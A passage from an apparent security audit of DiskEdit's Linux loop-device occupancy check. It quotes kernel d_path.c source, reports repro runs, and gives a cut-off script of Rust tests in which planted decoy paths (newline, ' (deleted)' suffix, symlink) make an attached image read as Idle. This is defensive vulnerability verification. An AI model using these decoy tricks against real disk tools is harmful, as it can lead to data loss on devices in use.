torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c）","location":"fs/d_path.c:104-125","quote":"static int __prepend_path(const struct dentry *dentry, const struct mount *mnt,\n\t\t\t  const struct path *root, struct prepend_buffer *p)\n{\n\twhile (dentry != root->dentry || &mnt->mnt != root->mnt) {\n\t\tconst struct dentry *parent = READ_ONCE(dentry->d_parent);\n\n\t\tif (dentry == mnt->mnt.mnt_root) {\n\t\t\tstruct mount *m = READ_ONCE(mnt->mnt_parent);\n\t\t\tstruct mnt_namespace *mnt_ns;\n\n\t\t\tif (likely(mnt != m)) {\n\t\t\t\tdentry = READ_ONCE(mnt->mnt_mountpoint);\n\t\t\t\tmnt = m;\n\t\t\t\tcontinue;\n\t\t\t}\n\t\t\t/* Global root */\n\t\t\tmnt_ns = READ_ONCE(mnt->mnt_ns);\n\t\t\t/* open-coded is_mounted() to use local mnt_ns */\n\t\t\tif (!IS_ERR_OR_NULL(mnt_ns) && !is_anon_ns(mnt_ns))\n\t\t\t\treturn 1;\t// absolute root\n\t\t\telse\n\t\t\t\treturn 2;\t// detached or not attached yet"},{"type":"primary","edition":"Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c）","location":"fs/d_path.c:156-196","quote":"static int prepend_path(const struct path *path,\n\t\t\tconst struct path *root,\n\t\t\tstruct prepend_buffer *p)\n{\n\tunsigned seq, m_seq = 0;\n\tstruct prepend_buffer b;\n\tint error;\n\n\trcu_read_lock();\nrestart_mnt:\n\tread_seqbegin_or_lock(&mount_lock, &m_seq);\n\tseq = 0;\n\trcu_read_lock();\nrestart:\n\tb = *p;\n\tread_seqbegin_or_lock(&rename_lock, &seq);\n\terror = __prepend_path(path->dentry, real_mount(path->mnt), root, &b);\n\tif (!(seq & 1))\n\t\trcu_read_unlock();\n\tif (need_seqretry(&rename_lock, seq)) {\n\t\tseq = 1;\n\t\tgoto restart;\n\t}\n\tdone_seqretry(&rename_lock, seq);\n\n\tif (!(m_seq & 1))\n\t\trcu_read_unlock();\n\tif (need_seqretry(&mount_lock, m_seq)) {\n\t\tm_seq = 1;\n\t\tgoto restart_mnt;\n\t}\n\tdone_seqretry(&mount_lock, m_seq);\n\n\tif (unlikely(error == 3))\n\t\tb = *p;\n\n\tif (b.len == p->len)\n\t\tprepend_char(&b, '/');\n\n\t*p = b;\n\treturn error;"},{"type":"primary","edition":"Linux v6.12 上游源码 torvalds/linux（fs/d_path.c，本地快照 linux-d_path.c）","location":"fs/d_path.c:255-295","quote":" * Convert a dentry into an ASCII path name. If the entry has been deleted\n * the string \" (deleted)\" is appended. Note that this is ambiguous.\n *\n * Returns a pointer into the buffer or an error code if the path was\n * too long. Note: Callers should use the returned pointer, not the passed\n * in buffer, to use the name! The implementation often starts at an offset\n * into the buffer, and may leave 0 bytes at the start.\n *\n * \"buflen\" should be positive.\n */\nchar *d_path(const struct path *path, char *buf, int buflen)\n{\n\tDECLARE_BUFFER(b, buf, buflen);\n\tstruct path root;\n\n\t/*\n\t * We have various synthetic filesystems that never get mounted.  On\n\t * these filesystems dentries are never used for lookup purposes, and\n\t * thus don't need to be hashed.  They also don't need a name until a\n\t * user wants to identify the object in /proc/pid/fd/.  The little hack\n\t * below allows us to generate a name for these objects on demand:\n\t *\n\t * Some pseudo inodes are mountable.  When they are mounted\n\t * path->dentry == path->mnt->mnt_root.  In that case don't call d_dname\n\t * and instead have d_path return the mounted path.\n\t */\n\tif (path->dentry->d_op && path->dentry->d_op->d_dname &&\n\t    (!IS_ROOT(path->dentry) || path->dentry != path->mnt->mnt_root))\n\t\treturn path->dentry->d_op->d_dname(path->dentry, buf, buflen);\n\n\trcu_read_lock();\n\tget_fs_root_rcu(current->fs, &root);\n\tif (unlikely(d_unlinked(path->dentry)))\n\t\tprepend(&b, \" (deleted)\", 11);\n\telse\n\t\tprepend_char(&b, 0);\n\tprepend_path(path, &root, &b);\n\trcu_read_unlock();\n\n\treturn extract_string(&b);\n}"},{"type":"run","command":"/tmp/diskedit-audit-scaffold/run_path_identity_repro.sh /workspace","exit":0,"summary":"脚本整体退出码 0（其内部按预期检查漏洞版安全测试退出码 101 与修复阶段退出码 0，任何阶段不符即整体非零退出）。未筛选 CASE 汇总行：\nCASE s0_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s0_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s0_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s0_tc filter=platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s1_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s1_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s1_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s2_t1 filter=platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s2_t2 filter=platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s2_t4 filter=platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nCASE s2_tc filter=platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 808 filtered out; finished in 0.00s\nALL_STAGES_EXPECTED_RESULTS_CONFIRMED"},{"type":"run","command":"/tmp/diskedit-audit-scaffold/run_third_owner_barrier_repro.sh /workspace","exit":0,"summary":"确定性 FIFO 栅栏实验脚本整体退出码 0。关键输出行：\nSTAGE s0_original exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.00s\ntest platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: \"bound to a block device through loop5\" } after_barrier_exchange=Idle\nSTAGE s1_at_eaccess_only exit=101 expected_exit=101 :: test result: FAILED. 0 passed; 1 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.01s\ntest platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: \"bound to a block device through loop5\" } after_barrier_exchange=Idle\nSTAGE s2_no_non_target_skip exit=0 expected_exit=0 :: test result: ok. 1 passed; 0 failed; 0 ignored; 0 measured; 806 filtered out; finished in 0.00s\ntest platform::linux::occupancy::f3_det_repro::f3_deterministic_third_party_owner_window ... F3_DETERMINISTIC euid=1000 dir_uid=500 access_W_OK_ret=-1 chain=NonReplaceable control_no_exchange=Used { evidence: \"bound to a block device through loop5\" } after_barrier_exchange=Unknown { why: \"loop loop5 non-empty sysfs fallback identity is not used to exclude target /opt/diskedit-f3-barrier-49290/alias.img\" }\nF3_ALL_DETERMINISTIC_STAGES_CONFIRMED"},{"type":"repro","steps":"在 Linux root 测试环境（/srv、/opt 可写且为 root 0755，不触碰真实 loop 或挂载）用随附两个自包含脚本各跑一遍：\n\nbash run_path_identity_repro.sh /workspace\nbash run_third_owner_barrier_repro.sh /workspace\n\n脚本 1 复制对象源到一次性 mktemp 目录，附加安全属性断言测试（真实 `observe_sysfs_backing`/`image_occupancy_source`，euid=1000 子进程，父进程无论子断言成败都清理 /srv 测试目录），跑三阶段：未改版预期 T1(换行)/T2(deleted)/T4(外来路径与中间symlink) 三个安全测试各退出码 101、负向控制退出码 0；仅 `strip_suffix('\\n')` 后 T1 退出码 0（Used）、T2/T4 仍 101；再把非空路径观测替换为保守 IdentityUnresolved 后四个测试全 0（Unknown/非 Idle）。\n脚本 2 在隔离副本用 FIFO 对独立 uid=500 目录属主进程和 uid=1000 DiskEdit 进程做确定性单次交换栅栏：未改版预期 exit 101 且输出 after_barrier_exchange=Idle、control_no_exchange=Used；仅 AT_EACCESS 预期仍 exit 101 且 Idle；取消非目标回退跳过预期 exit 0 且 after_barrier_exchange=Unknown。","result":"两套脚本均从 /workspace 实际重放并以 exit 0 完成（脚本内核对各子阶段期望退出码 101 或 0）。Stage 0 T1/T2/T4 分别观测到诱饵 inode 的 IdentityResolved(NonReplaceable) 与 Idle（安全断言 panic 导致测试 101）；Stage 1 换行 obs 精确回到 T 的 inode 且 `Used`；Stage 2 全部变 `Unknown`。F3 三阶段依次输出 after_barrier_exchange=Idle / Idle / Unknown，control_no_exchange 始终 `Used`，AT_EACCESS 单独修未消除 F3。","expected":"未修 b885761：M1 换行多剥与 M2 字面 ` (deleted)` 诱饵在静态 NonReplaceable 目录下把 loop 绑定的 T 报成 `Occupancy::Idle`（安全断言红）；仅剥单个换行不能修 M2/M3/M4；M4 在普通 uid 差异下 `NonReplaceable` 字面成立而 AT_EACCESS 不能修。修复目标：非空路径身份不能证明内核 backing inode 时不用于异身份排除（保守 `Unknown`），此时所有交换/诱饵用例不得返回 Idle（`Unknown`/`Used`）。","files":[{"path":"run_path_identity_repro.sh","content":"#!/usr/bin/env bash\n# Safety-assertion verification of path string re-resolution in unopenable-loop fallback.\n# Zero real loop or mount operations; uses ordinary files under /srv root 0755 and cleans every test dir.\nset -u\nSRC_ROOT=\"${1:-/workspace}\"\nWORK=\"$(mktemp -d /tmp/diskedit-path-verify.XXXXXX)\"\ncleanup() { rm -rf \"$WORK\"; }\ntrap cleanup EXIT\nmkdir -p \"$WORK/src\"\ntar -C \"$SRC_ROOT\" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C \"$WORK/src\" -xf - || exit 90\n[ ! -f \"$SRC_ROOT/Cargo.lock\" ] || cp \"$SRC_ROOT/Cargo.lock\" \"$WORK/src/Cargo.lock\"\ncat >> \"$WORK/src/src/platform/linux/occupancy.rs\" <<'RS_EOF'\n\n\n#[cfg(test)]\nmod r1_g1_tests {\n    use super::*;\n    use std::os::unix::fs::PermissionsExt;\n    use std::process::Command;\n\n    fn child_euid_1000() -> bool {\n        std::env::var(\"R1_G1_CHILD\").ok().as_deref() == Some(\"1\")\n    }\n\n    fn drop_to_1000() {\n        let rcg = unsafe { libc::setresgid(1000, 1000, 1000) };\n        assert_eq!(rcg, 0, \"setresgid failed: {}\", io::Error::last_os_error());\n        let rc = unsafe { libc::setresuid(1000, 1000, 1000) };\n        assert_eq!(rc, 0, \"setresuid failed: {}\", io::Error::last_os_error());\n        assert_eq!(unsafe { libc::geteuid() }, 1000);\n        assert_eq!(unsafe { libc::getegid() }, 1000);\n    }\n\n    fn run_in_child(filter: &str, base: &Path) -> bool {\n        let exe = std::env::current_exe().expect(\"current_exe\");\n        let out = Command::new(exe)\n            .arg(\"--test-threads=1\")\n            .arg(\"--nocapture\")\n            .arg(filter)\n            .env(\"R1_G1_CHILD\", \"1\")\n            .env(\"R1_G1_BASE\", base)\n            .output()\n            .expect(\"spawn child test process\");\n        eprintln!(\"{}\", String::from_utf8_lossy(&out.stderr));\n        out.status.success()\n    }\n\n    fn make_root_dir(p: &Path) {\n        std::fs::create_dir_all(p).unwrap();\n        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o755)).unwrap();\n    }\n\n    fn make_file(p: &Path, fill: u8) {\n        std::fs::write(p, vec![fill; 8192]).unwrap();\n        std::fs::set_permissions(p, std::fs::Permissions::from_mode(0o644)).unwrap();\n    }\n\n    fn write_fake_loop(sysfs: &Path, name: &str, raw: &[u8]) {\n        let dir = sysfs.join(\"block\").join(name).join(\"loop\");\n        make_root_dir(&dir);\n        let f = dir.join(\"backing_file\");\n        std::fs::write(&f, raw).unwrap();\n        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o644)).unwrap();\n    }\n\n    fn empty_swaps(path: &Path) {\n        std::fs::write(path, b\"Filename Type Size Used Priority\\n\").unwrap();\n        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o644)).unwrap();\n    }\n\n    fn identity_of(p: &Path) -> (u64, u64) {\n        let m = std::fs::metadata(p).unwrap();\n        (m.dev(), m.ino())\n    }\n\n    fn probe_unopenable(\n        sysfs: &Path,\n        swaps: &Path,\n        source: OccupancySource<'_>,\n        target_id: (u64, u64),\n    ) -> Occupancy {\n        image_occupancy_source(\n            sysfs,\n            swaps,\n            source,\n            target_id,\n            false,\n            |_| {\n                Err(LoopBackingError::NodeUnopenable(io::Error::from_raw_os_error(\n                    libc::EACCES,\n                )))\n            },\n            |name| observe_sysfs_backing(sysfs, name),\n        )\n        .expect(\"occupancy probe returns Ok\")\n    }\n\n    fn probe_kernel_ok(\n        sysfs: &Path,\n        swaps: &Path,\n        target_path: &Path,\n        target_id: (u64, u64),\n        kernel_backing_id: (u64, u64),\n    ) -> Occupancy {\n        image_occupancy_source(\n            sysfs,\n            swaps,\n            OccupancySource::Path(target_path),\n            target_id,\n            false,\n            move |_| Ok(LoopBacking::Identity(kernel_backing_id.0, kernel_backing_id.1)),\n            |name| observe_sysfs_backing(sysfs, name),\n        )\n        .expect(\"occupancy probe returns Ok\")\n    }\n\n    #[test]\n    fn r1_trailing_newline_trims_into_decoy_identity_and_idle() {\n        if child_euid_1000() {\n            let base = std::path::PathBuf::from(std::env::var(\"R1_G1_BASE\").unwrap());\n            drop_to_1000();\n            let sysfs = base.join(\"sysfs\");\n            let swaps = base.join(\"swaps\");\n            let dir = base.join(\"d\");\n            let target_nl = dir.join(\"img\\n\");\n            let decoy = dir.join(\"img\");\n            let t_id = identity_of(&target_nl);\n            let d_id = identity_of(&decoy);\n            assert_ne!(t_id, d_id);\n\n            let obs = observe_sysfs_backing(&sysfs, \"loop7\");\n            eprintln!(\"[OBS] newline obs = {obs:?}; true loop backing inode T = {t_id:?}; decoy inode D = {d_id:?}\");\n            assert_ne!(\n                obs,\n                UnopenableLoopBacking::IdentityResolved {\n                    dev: d_id.0,\n                    ino: d_id.1,\n                    replaceable: PathReplaceability::NonReplaceable,\n                },\n                \"must not resolve loop backing to decoy inode\"\n            );\n\n            let occ = probe_unopenable(&sysfs, &swaps, OccupancySource::Path(&target_nl), t_id);\n            eprintln!(\"[OBS] newline image_occupancy_source (loop node unopenable, allow_dm=false) = {occ:?}\");\n            assert!(!matches!(occ, Occupancy::Idle), \"safety violated: bound target reported Idle\");\n\n            let occ_used = probe_kernel_ok(&sysfs, &swaps, &target_nl, t_id, t_id);\n            eprintln!(\"[OBS] newline control A (loop node open, LOOP_GET_STATUS64 = T) = {occ_used:?}\");\n            assert!(matches!(occ_used, Occupancy::Used { .. }));\n\n            // Control B: Replaceable ancestor (udir pre-chowned to 1000 by parent).\n            let udir = base.join(\"udir\");\n            let ut_id = identity_of(&udir.join(\"target.img\"));\n            let uocc = probe_unopenable(\n                &base.join(\"usysfs\"),\n                &swaps,\n                OccupancySource::Path(&udir.join(\"target.img\")),\n                ut_id,\n            );\n            eprintln!(\"[OBS] newline control B (same decoy layout, ancestor udir owned by euid 1000 => Replaceable) = {uocc:?}\");\n            assert!(matches!(uocc, Occupancy::Unknown { .. }));\n            return;\n        }\n\n        let base = Path::new(\"/srv\").join(format!(\"r1g1_nl_{}\", std::process::id()));\n        let _ = std::fs::remove_dir_all(&base);\n        make_root_dir(&base);\n        let dir = base.join(\"d\");\n        make_root_dir(&dir);\n        make_file(&dir.join(\"img\\n\"), 0x00);\n        make_file(&dir.join(\"img\"), 0xAA);\n        write_fake_loop(\n            &base.join(\"sysfs\"),\n            \"loop7\",\n            format!(\"{}/img\\n\\n\", dir.display()).as_bytes(),\n        );\n        empty_swaps(&base.join(\"swaps\"));\n\n        let udir = base.join(\"udir\");\n        make_root_dir(&udir);\n        make_file(&udir.join(\"target.img\"), 0x00);\n        make_file(&udir.join(\"img\"), 0xAA);\n        write_fake_loop(\n            &base.join(\"usysfs\"),\n            \"loop7\",\n            format!(\"{}/img\\n\", udir.display()).as_bytes(),\n        );\n        let c_udir = std::ffi::CString::new(udir.as_os_str().as_bytes()).unwrap();\n        assert_eq!(unsafe { libc::chown(c_udir.as_ptr(), 1000, 1000) }, 0);\n\n        let child_ok = run_in_child(\"r1_trailing_newline_trims_into_decoy_identity_and_idle\", &base);\n        std::fs::remove_dir_all(&base).unwrap();\n        assert!(child_ok, \"child safety assertion failed\");\n    }\n\n    #[test]\n    fn r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle() {\n        if child_euid_1000() {\n            let base = std::path::PathBuf::from(std::env::var(\"R1_G1_BASE\").unwrap());\n            drop_to_1000();\n            let sysfs = base.join(\"sysfs\");\n            let swaps = base.join(\"swaps\");\n            let alias = base.join(\"alias_dir\").join(\"alias\");\n            let decoy = base.join(\"dir\").join(\"foo (deleted)\");\n            let t_id = identity_of(&alias);\n            let d_id = identity_of(&decoy);\n            assert_ne!(t_id, d_id);\n\n            let obs = observe_sysfs_backing(&sysfs, \"loop6\");\n            eprintln!(\"[OBS] (deleted) obs = {obs:?}; true bound inode T = {t_id:?}; literal '(deleted)' decoy inode D = {d_id:?}\");\n            assert_ne!(\n                obs,\n                UnopenableLoopBacking::IdentityResolved {\n                    dev: d_id.0,\n                    ino: d_id.1,\n                    replaceable: PathReplaceability::NonReplaceable,\n                },\n                \"must not resolve loop backing to decoy inode\"\n            );\n\n            let occ = probe_unopenable(&sysfs, &swaps, OccupancySource::Path(&alias), t_id);\n            eprintln!(\"[OBS] (deleted) image_occupancy_source Path = {occ:?}\");\n            assert!(!matches!(occ, Occupancy::Idle), \"safety violated: bound target reported Idle\");\n\n            let handle = std::fs::File::open(&alias).unwrap();\n            let occ_handle = probe_unopenable(\n                &sysfs,\n                &swaps,\n                OccupancySource::File {\n                    file: &handle,\n                    label: &alias,\n                },\n                t_id,\n            );\n            eprintln!(\"[OBS] (deleted) image_occupancy_source File(handle, mirrors occupancy_attached_to) = {occ_handle:?}\");\n            assert!(!matches!(occ_handle, Occupancy::Idle), \"handle source reported Idle\");\n\n            let occ_used = probe_kernel_ok(&sysfs, &swaps, &alias, t_id, t_id);\n            eprintln!(\"[OBS] (deleted) control A (loop node open, kernel identity = T) = {occ_used:?}\");\n            assert!(matches!(occ_used, Occupancy::Used { .. }));\n            return;\n        }\n\n        let base = Path::new(\"/srv\").join(format!(\"r1g1_del_{}\", std::process::id()));\n        let _ = std::fs::remove_dir_all(&base);\n        make_root_dir(&base);\n        make_root_dir(&base.join(\"dir\"));\n        make_root_dir(&base.join(\"alias_dir\"));\n        let foo = base.join(\"dir\").join(\"foo\");\n        make_file(&foo, 0x00);\n        std::fs::hard_link(&foo, base.join(\"alias_dir\").join(\"alias\")).unwrap();\n        let open_foo = std::fs::File::open(&foo).unwrap();\n        std::fs::remove_file(&foo).unwrap();\n        make_file(&base.join(\"dir\").join(\"foo (deleted)\"), 0x55);\n\n        // Ordinary-file observation of kernel d_path output on this live 5.15.120 kernel:\n        let fd_meta = open_foo.metadata().unwrap();\n        let dpath_str = std::fs::read_link(format!(\"/proc/self/fd/{}\", open_foo.as_raw_fd())).unwrap();\n        eprintln!(\"[OBS] live 5.15.120 ordinary-file readlink(/proc/self/fd) after unlink = {dpath_str:?}\");\n        assert_eq!(\n            dpath_str,\n            std::path::PathBuf::from(format!(\"{} (deleted)\", foo.display()))\n        );\n        let reopened_via_dpath = std::fs::symlink_metadata(&dpath_str).unwrap();\n        assert_eq!(\n            (reopened_via_dpath.dev(), reopened_via_dpath.ino()),\n            identity_of(&base.join(\"dir\").join(\"foo (deleted)\"))\n        );\n        assert_ne!(\n            (fd_meta.dev(), fd_meta.ino()),\n            (reopened_via_dpath.dev(), reopened_via_dpath.ino())\n        );\n\n        write_fake_loop(\n            &base.join(\"sysfs\"),\n            \"loop6\",\n            format!(\"{} (deleted)\\n\", foo.display()).as_bytes(),\n        );\n        empty_swaps(&base.join(\"swaps\"));\n        let child_ok = run_in_child(\"r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle\", &base);\n        drop(open_foo);\n        std::fs::remove_dir_all(&base).unwrap();\n        assert!(child_ok, \"child safety assertion failed\");\n    }\n\n    #[test]\n    fn r1_non_utf8_and_edge_trailing_newline_directions() {\n        if child_euid_1000() {\n            let base = std::path::PathBuf::from(std::env::var(\"R1_G1_BASE\").unwrap());\n            drop_to_1000();\n            let swaps = base.join(\"swaps\");\n\n            let sys_nu = base.join(\"sys_nu\");\n            let obs_nu = observe_sysfs_backing(&sys_nu, \"loop_nu\");\n            let real_t = identity_of(&base.join(\"d\").join(\"target.img\"));\n            let occ_nu = probe_unopenable(\n                &sys_nu,\n                &swaps,\n                OccupancySource::Path(&base.join(\"d\").join(\"target.img\")),\n                real_t,\n            );\n            eprintln!(\"[OBS] non-UTF-8 backing_file obs = {obs_nu:?}, occupancy = {occ_nu:?}\");\n            assert_eq!(obs_nu, UnopenableLoopBacking::AttributeUnreadable);\n            match &occ_nu {\n                Occupancy::Unknown { why } => assert!(why.contains(\"sysfs backing_file cannot be read\"), \"unexpected why: {why}\"),\n                other => panic!(\"expected Unknown, got {other:?}\"),\n            }\n\n            let sys_b = base.join(\"sys_b\");\n            let only_nl_target = base.join(\"d2\").join(\"\\n\");\n            let only_nl_id = identity_of(&only_nl_target);\n            let obs_b = observe_sysfs_backing(&sys_b, \"loop_onlynl\");\n            let occ_b = probe_unopenable(\n                &sys_b,\n                &swaps,\n                OccupancySource::Path(&only_nl_target),\n                only_nl_id,\n            );\n            eprintln!(\"[OBS] filename-only-newline ('/d2/\\\\n') obs = {obs_b:?}, occupancy = {occ_b:?}\");\n            assert!(!matches!(occ_b, Occupancy::Idle), \"pure-newline filename must not be Idle\");\nassert!(matches!(&occ_b, Occupancy::Unknown { .. } | Occupancy::Used { .. }), \"expected Unknown or Used, got {occ_b:?}\");\n\n            let sys_c = base.join(\"sys_c\");\n            let mid_nl_target = base.join(\"d\").join(\"a\\nb.img\");\n            let mid_id = identity_of(&mid_nl_target);\n            let obs_c = observe_sysfs_backing(&sys_c, \"loop_midnl\");\n            let occ_c = probe_unopenable(\n                &sys_c,\n                &swaps,\n                OccupancySource::Path(&mid_nl_target),\n                mid_id,\n            );\n            eprintln!(\"[OBS] interior-newline ('a\\\\nb.img') obs = {obs_c:?}, occupancy = {occ_c:?}\");\n            let _ = mid_id;\n            assert!(matches!(obs_c, UnopenableLoopBacking::IdentityResolved { .. } | UnopenableLoopBacking::IdentityUnresolved));\n            assert!(!matches!(occ_c, Occupancy::Idle));\n            return;\n        }\n\n        let base = Path::new(\"/srv\").join(format!(\"r1g1_edges_{}\", std::process::id()));\n        let _ = std::fs::remove_dir_all(&base);\n        make_root_dir(&base);\n        make_root_dir(&base.join(\"d\"));\n        make_file(&base.join(\"d\").join(\"target.img\"), 0x00);\n        let mut raw_nu = Vec::new();\n        raw_nu.extend_from_slice(format!(\"{}/bad\", base.join(\"d\").display()).as_bytes());\n        raw_nu.push(0xff);\n        raw_nu.extend_from_slice(b\".img\\n\");\n        write_fake_loop(&base.join(\"sys_nu\"), \"loop_nu\", &raw_nu);\n\n        make_root_dir(&base.join(\"d2\"));\n        make_file(&base.join(\"d2\").join(\"\\n\"), 0x00);\n        write_fake_loop(\n            &base.join(\"sys_b\"),\n            \"loop_onlynl\",\n            format!(\"{}/\\n\\n\", base.join(\"d2\").display()).as_bytes(),\n        );\n\n        make_file(&base.join(\"d\").join(\"a\\nb.img\"), 0x00);\n        write_fake_loop(\n            &base.join(\"sys_c\"),\n            \"loop_midnl\",\n            format!(\"{}/a\\nb.img\\n\", base.join(\"d\").display()).as_bytes(),\n        );\n        empty_swaps(&base.join(\"swaps\"));\n\n        let child_ok = run_in_child(\"r1_non_utf8_and_edge_trailing_newline_directions\", &base);\n        std::fs::remove_dir_all(&base).unwrap();\n        assert!(child_ok, \"child safety assertion failed\");\n    }\n\n    #[test]\n    fn r1_intermediate_symlink_and_foreign_path_userspace_half() {\n        if child_euid_1000() {\n            let base = std::path::PathBuf::from(std::env::var(\"R1_G1_BASE\").unwrap());\n            drop_to_1000();\n            let sysfs = base.join(\"sysfs\");\n            let swaps = base.join(\"swaps\");\n\n            let symlink_leaf_path = base.join(\"ns_a\").join(\"sub\").join(\"img\");\n            let decoy_id = identity_of(&symlink_leaf_path);\n            let true_target = base.join(\"ns_b\").join(\"img\");\n            let t_id = identity_of(&true_target);\n            assert_ne!(decoy_id, t_id);\n            let obs = observe_sysfs_backing(&sysfs, \"loop_link\");\n            eprintln!(\"[OBS] intermediate-symlink path obs = {obs:?}; decoy via symlink = {decoy_id:?}; true target = {t_id:?}\");\n            assert_ne!(\n                obs,\n                UnopenableLoopBacking::IdentityResolved {\n                    dev: decoy_id.0,\n                    ino: decoy_id.1,\n                    replaceable: PathReplaceability::NonReplaceable,\n                },\n                \"must not treat symlink target decoy as bound inode\"\n            );\n            let occ = probe_unopenable(\n                &sysfs,\n                &swaps,\n                OccupancySource::Path(&true_target),\n                t_id,\n            );\n            eprintln!(\"[OBS] foreign-path/intermediate-symlink occupancy = {occ:?}\");\n            assert!(!matches!(occ, Occupancy::Idle), \"safety violated: bound target reported Idle\");\n\n            // Also test plain foreign-namespace/overmount string (no symlink at all):\n            // backing_file names ns_c/img (decoy) while target T is ns_b/img.\n            let occ_plain = probe_unopenable(\n                &base.join(\"plain_sysfs\"),\n                &swaps,\n                OccupancySource::Path(&true_target),\n                t_id,\n            );\n            eprintln!(\"[OBS] plain foreign/overmount decoy string (no symlink, NonReplaceable) occupancy = {occ_plain:?}\");\n            assert!(!matches!(occ_plain, Occupancy::Idle), \"foreign/overmount decoy string produced Idle\");\n            return;\n        }\n\n        let base = Path::new(\"/srv\").join(format!(\"r1g1_link_{}\", std::process::id()));\n        let _ = std::fs::remove_dir_all(&base);\n        make_root_dir(&base);\n        make_root_dir(&base.join(\"real_dir\"));\n        make_file(&base.join(\"real_dir\").join(\"img\"), 0xAA); // decoy\n        make_root_dir(&base.join(\"ns_a\"));\n        std::os::unix::fs::symlink(base.join(\"real_dir\"), base.join(\"ns_a\").join(\"sub\")).unwrap();\n        make_root_dir(&base.join(\"ns_c\"));\n        make_file(&base.join(\"ns_c\").join(\"img\"), 0xAA); // plain decoy\n\n        make_root_dir(&base.join(\"ns_b\"));\n        make_file(&base.join(\"ns_b\").join(\"img\"), 0x00); // true target inode\n\n        write_fake_loop(\n            &base.join(\"sysfs\"),\n            \"loop_link\",\n            format!(\"{}/sub/img\\n\", base.join(\"ns_a\").display()).as_bytes(),\n        );\n        write_fake_loop(\n            &base.join(\"plain_sysfs\"),\n            \"loop_link\",\n            format!(\"{}/img\\n\", base.join(\"ns_c\").display()).as_bytes(),\n        );\n        empty_swaps(&base.join(\"swaps\"));\n        let child_ok = run_in_child(\"r1_intermediate_symlink_and_foreign_path_userspace_half\", &base);\n        std::fs::remove_dir_all(&base).unwrap();\n        assert!(child_ok, \"child safety assertion failed\");\n    }\n}\n\nRS_EOF\n\nexport CARGO_TARGET_DIR=\"$WORK/target\"\ncd \"$WORK/src\" || exit 91\n\nrun_one() {\n  local label=\"$1\" filter=\"$2\" expect_rc=\"$3\"\n  cargo test --offline --lib \"$filter\" -- --exact --test-threads=1 --nocapture > \"$WORK/${label}.log\" 2>&1\n  local rc=$?\n  local line\n  line=\"$(grep 'test result:' \"$WORK/${label}.log\" | tail -n 1)\"\n  echo \"CASE ${label} filter=${filter} exit=${rc} expected_exit=${expect_rc} :: ${line}\"\n  if [ \"$rc\" -ne \"$expect_rc\" ]; then\n    cat \"$WORK/${label}.log\"\n    exit 95\n  fi\n  grep '\\[OBS\\]' \"$WORK/${label}.log\" || true\n}\n\nT1='platform::linux::occupancy::r1_g1_tests::r1_trailing_newline_trims_into_decoy_identity_and_idle'\nT2='platform::linux::occupancy::r1_g1_tests::r1_deleted_suffix_resolves_to_literal_deleted_decoy_and_idle'\nT4='platform::linux::occupancy::r1_g1_tests::r1_intermediate_symlink_and_foreign_path_userspace_half'\nTC='platform::linux::occupancy::r1_g1_tests::r1_non_utf8_and_edge_trailing_newline_directions'\n\necho '=== STAGE 0: unmodified b885761 (safety assertions must be RED for T1,T2,T4; controls GREEN) ==='\nrun_one s0_t1 \"$T1\" 101\nrun_one s0_t2 